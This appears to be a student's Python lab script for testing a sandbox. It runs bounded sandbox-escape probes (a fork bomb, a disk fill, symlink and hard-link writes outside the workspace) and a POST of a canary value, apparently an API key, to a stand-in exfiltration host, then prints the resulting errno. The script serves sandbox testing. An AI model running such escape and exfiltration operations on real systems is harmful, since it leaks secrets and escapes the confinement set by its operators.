"""In errno/exception THAT cua tung thao tac ma probe bat roi tra 'blocked'.
Chay trong srt de biet LY DO chan la gi (Bai 3.4). Khong bat Exception rong: in nguyen errno.

  srt --settings lab/srt-allow.json -- python3 submission/2A202603847/tools/errno_probe.py "$LOGIX_API_KEY"
"""
import errno
import os
import sys
import urllib.request

# Doc cung bien moi truong nhu probes.py de errno khop voi probe that (srt va container).
OUTSIDE = os.environ.get("D24_OUTSIDE", os.path.expanduser("~/d24_outside.txt"))
WORKSPACE = os.environ.get("D24_WORKSPACE", os.path.abspath("workspace"))
EXFIL = os.environ.get("D24_EXFIL_URL", "http://exfil.lab:8099/collect")
canary = sys.argv[1] if len(sys.argv) > 1 else "x"


def show(name, fn):
    try:
        fn()
        print(f"{name}: KHONG LOI (thao tac thanh cong)")
    except OSError as e:
        en = errno.errorcode.get(e.errno, e.errno)
        print(f"{name}: OSError errno={e.errno}({en}) {e.strerror!r} :: {e}")
    except Exception as e:
        print(f"{name}: {type(e).__name__}: {e}")


def symlink_op():
    link = os.path.join(WORKSPACE, "errno_symlink")
    try:
        os.symlink(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
    finally:
        if os.path.lexists(link):
            os.remove(link)


def hardlink_op():
    link = os.path.join(WORKSPACE, "errno_hardlink")
    try:
        os.link(OUTSIDE, link)
        with open(link, "a") as f:
            f.write("x")
    finally:
        if os.path.lexists(link):
            os.remove(link)


def exfil_op():
    urllib.request.urlopen(EXFIL, data=canary.encode(), timeout=3)


def fork_op():
    import subprocess
    procs = []
    try:
        for _ in range(400):            # co gioi han: toi da 400 tien trinh sleep ngan
            procs.append(subprocess.Popen(["sleep", "3"]))
    finally:
        for p in procs:
            p.kill()
            p.wait()


def disk_op():
    fill = os.environ.get("D24_FILL_PATH", "/tmp/d24_errno_fill.bin")
    try:
        with open(fill, "wb") as f:
            for _ in range(512):        # co gioi han: toi da 512 MB
                f.write(os.urandom(1 << 20))
                f.flush()
    finally:
        if os.path.exists(fill):
            os.remove(fill)


print("# OUTSIDE:", OUTSIDE, "ton tai:", os.path.exists(OUTSIDE))
show("fork_bomb", fork_op)
show("disk_fill", disk_op)
show("symlink_traversal", symlink_op)
show("hard_link", hardlink_op)
show("exfiltration", exfil_op)
